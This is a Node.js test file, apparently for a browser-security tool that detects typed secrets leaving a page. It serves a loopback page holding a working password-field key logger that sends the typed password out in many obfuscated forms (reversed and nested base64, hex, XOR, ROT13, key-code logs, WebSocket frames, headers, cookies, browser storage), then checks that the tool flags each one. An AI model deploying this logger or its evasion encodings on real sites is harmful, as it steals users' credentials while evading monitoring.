'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// A key logger on a password field, typed into the way a person types (Shift held for capitals and symbols, one wrong character
// removed with Backspace), sending what it saw in the shapes such scripts use: the array of KeyboardEvent.key values, an array of
// {key, t} objects, the keys joined into one string (Shift and Backspace written into it), the same with the names in brackets in a
// form body, a comma list in a socket frame, the KeyboardEvent.code names and the keyCode numbers (no letter case in those); and the field value base64-encoded backwards, base64 of base64, hex of base64, and
// written backwards (the value two levels down may be found as its own base64, as here, where it starts on a 3-byte boundary). The typed text is never contiguous in the key logs (Shift and Backspace break it), and not readable in the
// other payloads. Each is found with the encoding named; no event holds the value; the case verifies. Loopback only.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib'); const { WebSocketServer } = require('ws');
const VALUE = 'Fwr.Q7k2-Test@Pass'; // made up
const hits = new Map(); const frames = [];
const PAGE = `<!doctype html><html><body><input type="password" id="pw" autocomplete="current-password">
<script>
var keys = [], objs = [], codes = [], kcs = []; document.addEventListener('keydown', function (e) { keys.push(e.key); objs.push({ key: e.key, t: Math.round(e.timeStamp) }); codes.push({ code: e.code }); kcs.push(e.keyCode); }, true);
var ws = new WebSocket('ws://' + location.host + '/ws');
function hex(s) { var o = ''; for (var i = 0; i < s.length; i++) o += ('0' + s.charCodeAt(i).toString(16)).slice(-2); return o; }
function post(u, body, type) { fetch(u, { method: 'POST', headers: { 'content-type': type || 'application/json' }, body: body }); }
var t = setInterval(function () { var v = document.getElementById('pw').value; if (v.length < ${VALUE.length}) return; clearInterval(t);
  setTimeout(function () {
    var rec = JSON.stringify({ p: v, ua: navigator.userAgent.slice(0, 40) });
    post('/hit/arr', JSON.stringify({ log: keys }));
    post('/hit/obj', JSON.stringify({ ev: objs }));
    navigator.sendBeacon('/hit/joined', keys.join(''));
    post('/hit/brackets', 'k=' + encodeURIComponent(keys.map(function (k) { return k.length > 1 ? '[' + k + ']' : k; }).join('')), 'application/x-www-form-urlencoded');
    ws.send(keys.join(','));
    var vb = new TextEncoder().encode(v); var pb = new Uint8Array(5 + vb.length + 3); pb.set([8, 150, 1, 0x1a, vb.length]); pb.set(vb, 5); pb.set([0x20, 0, 255], 5 + vb.length); setTimeout(function () { ws.send(pb); }, 100);
    post('/hit/rev', JSON.stringify({ d: btoa(rec).split('').reverse().join('') }));
    post('/hit/b64b64', JSON.stringify({ d: btoa(btoa(rec)) }));
    post('/hit/hexb64', JSON.stringify({ d: hex(btoa(rec)) }));
    post('/hit/back', JSON.stringify({ x: v.split('').reverse().join('') }));
    post('/hit/codes', JSON.stringify({ ev: codes }));
    localStorage.setItem('kl_buffer', JSON.stringify(keys));
    localStorage.setItem('kl_long', JSON.stringify(objs));
    var idb = indexedDB.open('kl_db', 1); idb.onupgradeneeded = function () { idb.result.createObjectStore('keystore'); }; idb.onsuccess = function () { idb.result.transaction('keystore', 'readwrite').objectStore('keystore').put({ log: keys, at: Date.now() }, 'k1'); };
    fetch('/hit/hdr', { headers: { 'X-Track': btoa(rec) } });
    document.cookie = 'fwrv=' + encodeURIComponent(v) + '; path=/'; fetch('/hit/ck');
    navigator.sendBeacon('/hit/kc', 'k=' + kcs.join(','));
    var xk = 'Sk1m', xo = ''; for (var xi = 0; xi < rec.length; xi++) xo += String.fromCharCode(rec.charCodeAt(xi) ^ xk.charCodeAt(xi % xk.length)); post('/hit/xor', JSON.stringify({ d: btoa(xo) }));
    post('/hit/rot13', JSON.stringify({ v: v.replace(/[a-z]/gi, function (c) { var b = c <= 'Z' ? 65 : 97; return String.fromCharCode((c.charCodeAt(0) - b + 13) % 26 + b); }) }));
  }, 600);
}, 200);
</script></body></html>`;
const srv = http.createServer((q, s) => {
  if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); }
  if (q.url.startsWith('/hit/')) { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { hits.set(q.url, Buffer.concat(b)); s.end('ok'); }); return; }
  s.end('');
});
const wss = new WebSocketServer({ server: srv, path: '/ws' }); wss.on('connection', (c) => c.on('message', (m) => frames.push(String(m))));
srv.listen(0, '127.0.0.1', () => {
  const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'keylog-exfil-test', url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '5000', FWR_LURE_TYPE: VALUE, FWR_LURE_TYPE_FIELD: 'password', FWR_LURE_TYPE_KEYS: 'real', FWR_LURE_TYPE_TYPO: '5' };
  const root = path.join(__dirname, '..'); const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
  const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
  child.on('exit', (code) => {
    srv.close(); wss.close();
    (async () => { try {
      assert.equal(code, 0, log.slice(-1500)); const m = log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
      const paths = ['/hit/arr', '/hit/obj', '/hit/joined', '/hit/brackets', '/hit/rev', '/hit/b64b64', '/hit/hexb64', '/hit/back', '/hit/codes', '/hit/kc', '/hit/xor', '/hit/rot13', '/hit/hdr', '/hit/ck'];
      assert.deepEqual([...hits.keys()].sort(), [...paths].sort(), 'the server got the fourteen requests'); assert.equal(frames.length, 2, 'the server got the text frame and the binary frame');
      // typed as a person types: the logger saw Shift and Backspace, so the text is not contiguous in what it sent
      const joined = hits.get('/hit/joined').toString(); assert.ok(/Shift/.test(joined) && /Backspace/.test(joined), 'the key log holds Shift and Backspace: ' + joined.length + ' characters');
      // the physical-key logs hold code names and key numbers, Shift and Backspace among them
      assert.ok(/ShiftLeft|ShiftRight/.test(hits.get('/hit/codes').toString()) && /Backspace/.test(hits.get('/hit/codes').toString()), 'code log: ' + hits.get('/hit/codes').toString());
      assert.ok(/(^|[=,])16(,|$)/.test(hits.get('/hit/kc').toString()) && /(^|[=,])8(,|$)/.test(hits.get('/hit/kc').toString()), 'keyCode log: ' + hits.get('/hit/kc').toString());
      for (const [u, b] of hits) assert.ok(!b.toString().includes(VALUE) && !decodeURIComponent(b.toString().replace(/\+/g, ' ')).includes(VALUE), u + ': the value is not readable as written in what was sent');
      assert.ok(!frames[0].includes(VALUE), 'nor in the frame');
      const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const text = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString();
      const ev = text.split(String.fromCharCode(10)).filter(Boolean).map(JSON.parse); const byId = new Map(ev.map((e) => [e.event_id, e])); const rel = (u) => String(u || '').replace(/^\w+:\/\/[^/]+/, '');
      const found = ev.filter((e) => e.type === 'typed-secret-sent').map((e) => ({ at: rel((byId.get(e.ref_event_id) || {}).url), enc: e.encoding, whole: e.whole_value, len: e.value_length }));
      const PHYS = /^as a key log of physical keys \(key codes: compared without letter case, a shifted symbol as its key, US layout\)$/;
      const KEYLOG = /^as a key log \(key names such as Shift left out, Backspace applied\)$/;
      const want = [['/hit/arr', KEYLOG], ['/hit/obj', KEYLOG], ['/hit/joined', KEYLOG], ['/hit/brackets', KEYLOG], ['/ws', KEYLOG], ['/hit/rev', /^inside reversed base64$/], ['/hit/b64b64', /^(base64|inside base64), inside base64$/], ['/hit/hexb64', /^(base64|inside base64), inside hex$/], ['/hit/back', /^written backwards$/], ['/hit/codes', PHYS], ['/hit/kc', PHYS], ['/hit/xor', /^XOR with a repeating 4-byte key \(worked out from the typed value\), inside base64$/], ['/hit/rot13', /^with its letters shifted 13 places \(ROT13\)$/]];
      for (const [u, re] of want) assert.ok(found.some((f) => f.at === u && re.test(f.enc) && f.whole === true && f.len === VALUE.length), u + ' found whole: ' + JSON.stringify(found) + (u === '/hit/codes' || u === '/hit/kc' ? ' sent: ' + hits.get(u).toString() : ''));
      assert.ok(!text.split(String.fromCharCode(10)).filter((l) => /typed-secret-sent/.test(l)).some((l) => l.includes(VALUE) || l.includes(VALUE.split('').reverse().join(''))), 'no finding holds the value');
      const M = require('../lib/case-model'); const obs = M.deriveObservations(M.buildCaseModel({ manifest: { case_id: m[1] }, events: ev, artifacts: [] }), ev); assert.ok(obs.length > 0, 'the model reads the case');
      const bin = ev.filter((e) => e.type === 'typed-secret-sent' && e.where === 'in a binary socket frame'); assert.ok(bin.some((e) => e.encoding === 'as written' && e.whole_value === true && e.value_length === VALUE.length), 'the value in a binary frame, at byte 5, is found as written: ' + JSON.stringify(bin.map((e) => [e.where, e.encoding, e.whole_value])));
      assert.ok(ev.some((e) => e.type === 'websocket-frame-sent' && e.opcode === 2), 'the binary frame is journaled');
      { const fr = ev.filter((e) => e.type === 'websocket-frame-sent'); assert.ok(fr.length && fr.every((e) => typeof e.wall_time === 'number' && Math.abs(e.wall_time * 1000 - Date.parse(e.timestamp_utc)) < 5000), 'each sent frame carries the time it was sent, on the wall clock: ' + JSON.stringify(fr.slice(0, 3).map((e) => [e.wall_time, e.timestamp_utc]))); }
      const st = ev.filter((e) => e.type === 'typed-text-stored').map((e) => [e.storage_kind, e.store, e.key, e.whole_value, e.encoding].join(' | '));
      assert.ok(st.some((x) => /^storage [|] localStorage [|] kl_buffer [|] true [|] as a key log/.test(x)), 'the key log buffered in localStorage: ' + JSON.stringify(st));
      assert.ok(st.some((x) => /^cookie [|] document[.]cookie [|] fwrv [|] true [|]/.test(x)), 'the value written to a cookie: ' + JSON.stringify(st));
      assert.ok(st.some((x) => /^storage [|] localStorage [|] kl_long [|] true [|] as a key log/.test(x)), 'a key log longer than 400 characters: ' + JSON.stringify(st));
      assert.ok(st.some((x) => /^storage [|] indexedDB [|] keystore [|] true [|] as a key log/.test(x)), 'a key log written to IndexedDB: ' + JSON.stringify(st));
      assert.ok(!text.split(String.fromCharCode(10)).filter((l) => /typed-text-stored/.test(l)).some((l) => l.includes(VALUE)), 'no stored-text finding holds the value');
      const hdr = ev.filter((e) => e.type === 'typed-secret-sent' && /request header$/.test(e.where || '')).map((e) => e.where + ' | ' + e.encoding + ' | ' + e.whole_value);
      assert.ok(hdr.some((h) => /^in the X-Track request header [|] (inside )?base64 [|] true$/.test(h)), 'the value base64-encoded in a custom header: ' + JSON.stringify(hdr));
      assert.ok(hdr.some((h) => /^in the Cookie request header [|] URL-encoded [|] true$/.test(h)), 'the value in a cookie the next request carried: ' + JSON.stringify(hdr));
      const v = await verifyCase(dir); assert.equal(v.valid, true); if (!process.env.FWR_KEEP_LIVE_CASE) for (const p of [dir, dir + ".webcase.zip", dir + ".webcase.zip.sha256"]) fs.rmSync(p, { recursive: true, force: true }); // the case and its package
      console.log(JSON.stringify({ ok: true, test: 'a key log typed with Shift and Backspace, and backwards and nested encodings', findings: found.length }));
    } catch (e) { console.error(e); process.exitCode = 1; } })();
  });
});
